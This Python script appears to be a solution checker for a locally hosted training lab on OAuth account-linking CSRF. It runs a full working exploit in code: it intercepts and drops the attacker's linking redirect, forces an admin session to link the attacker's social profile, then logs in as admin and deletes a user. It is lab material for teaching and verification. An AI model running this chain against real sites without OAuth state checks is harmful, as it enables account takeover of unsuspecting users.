#!/usr/bin/env python3
"""
Verify: Forced OAuth profile linking (CSRF).

Mirrors the official solution:
  1. Log in to the blog as wiener:peter.
  2. "Attach a social profile" → log in on the social network
     (peter.wiener:hotdog) → redirected back with ?code=... (NO state).
  3. Re-run the attach flow, INTERCEPT the /oauth-linking?code=... redirect
     and DROP it (so the code stays valid).
  4. Make the VICTIM (admin, always logged in on the blog) visit
     /oauth-linking?code=ATTACKER-CODE → the attacker's social profile is
     linked to the admin's account.
  5. Log out, "Log in with social media" → you are the admin. Delete carlos.
"""
import http.cookiejar
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:4200"
BLOG = "blog.lvh.me:4200"
SOCIAL = "social.lvh.me:4200"


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    """Never follow redirects ourselves — Browser.follow() does it manually
    so that every hop still goes through BASE with the right Host header."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


class Browser:
    """Cookie-carrying browser; every request goes to BASE with a Host header,
    redirects are followed manually so cookies stay attached to BASE."""

    def __init__(self):
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar), _NoRedirect())

    def _send(self, host, path, data=None):
        url = f"{BASE}{path}"
        req = urllib.request.Request(url, data=data)
        req.add_header("Host", host)
        if data is not None:
            req.add_header("Content-Type", "application/x-www-form-urlencoded")
        try:
            resp = self.opener.open(req, timeout=8)
            return resp.status, resp.headers.get("Location"), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            loc = e.headers.get("Location") if e.headers else None
            return e.code, loc, e.read().decode("utf-8", "replace")

    def follow(self, host, path, data=None, drop=None):
        """Follow the redirect chain; `drop(path_fragment)` returns True to
        stop (and return) when a Location contains that fragment."""
        cur_host, cur_path = host, path
        for _ in range(10):
            st, loc, body = self._send(cur_host, cur_path, data)
            data = None  # only the first request may carry a body
            if st not in (301, 302, 303) or not loc:
                return st, cur_host, cur_path, body
            if drop and drop in loc:
                return st, cur_host, loc, body   # dropped: code stays valid
            parsed = urllib.parse.urlparse(loc)
            if parsed.netloc:
                cur_host = parsed.netloc          # e.g. blog.lvh.me:4200
                cur_path = urllib.parse.urlunparse(("", "", parsed.path,
                                                    "", parsed.query, ""))
            else:
                cur_path = loc
        return st, cur_host, cur_path, body

    def get(self, host, path, drop=None):
        return self.follow(host, path, drop=drop)

    def post(self, host, path, fields, drop=None):
        return self.follow(host, path,
                           urllib.parse.urlencode(fields).encode(), drop=drop)


def main():
    attacker = Browser()

    # 1) blog login as wiener
    st, h, p, body = attacker.post(BLOG, "/login", {"username": "wiener", "password": "peter"})
    print(f"[1] blog login wiener -> {st} ({'Logged in as' in body})")

    # 2) attach social profile (first run, consumes a code — just proves flow)
    st, h, p, body = attacker.get(BLOG, "/attach-social")
    print(f"[2] attach-social -> {st}")
    st, h, p, body = attacker.post(SOCIAL, "/social-login-do",
                                    {"username": "peter.wiener", "password": "hotdog",
                                     "redirect_uri": f"http://{BLOG}/oauth-linking",
                                     "client_id": "lab-blog-client"})
    print(f"    social login + attach -> {st} (linked? {'peter.wiener' in body})")

    # 3) re-run and DROP the /oauth-linking?code=... redirect
    st, h, dropped, body = attacker.get(BLOG, "/attach-social",
                                         drop="/oauth-linking?code=")
    print(f"[3] intercepted & dropped redirect -> {dropped[:80]}...")
    assert "code=" in dropped
    victim_path = "/oauth-linking" + dropped.split("/oauth-linking", 1)[1]

    # 4) the VICTIM (admin, always logged in on the blog) visits that URL
    victim = Browser()
    victim.post(BLOG, "/login", {"username": "admin", "password": "adminpass"})
    st, h, p, body = victim.get(BLOG, victim_path)
    print(f"[4] victim forced-link -> {st} (attacker profile on admin: {'peter.wiener' in body})")

    # 5) attacker logs out, then "log in with social media" → becomes admin
    attacker.get(BLOG, "/logout")
    st, h, p, body = attacker.get(BLOG, "/social-login")
    admin_ok = "Logged in as <b>admin</b>" in body
    print(f"[5] social-login -> {st}: admin? {admin_ok}")
    st, h, p, body = attacker.get(BLOG, "/admin/delete?username=carlos")
    solved = "Congratulations" in body
    print(f"[6] delete carlos -> {st}: solved = {solved}")

    print("\nRESULT:", "SOLVED" if (admin_ok and solved) else "RETRY")


if __name__ == "__main__":
    main()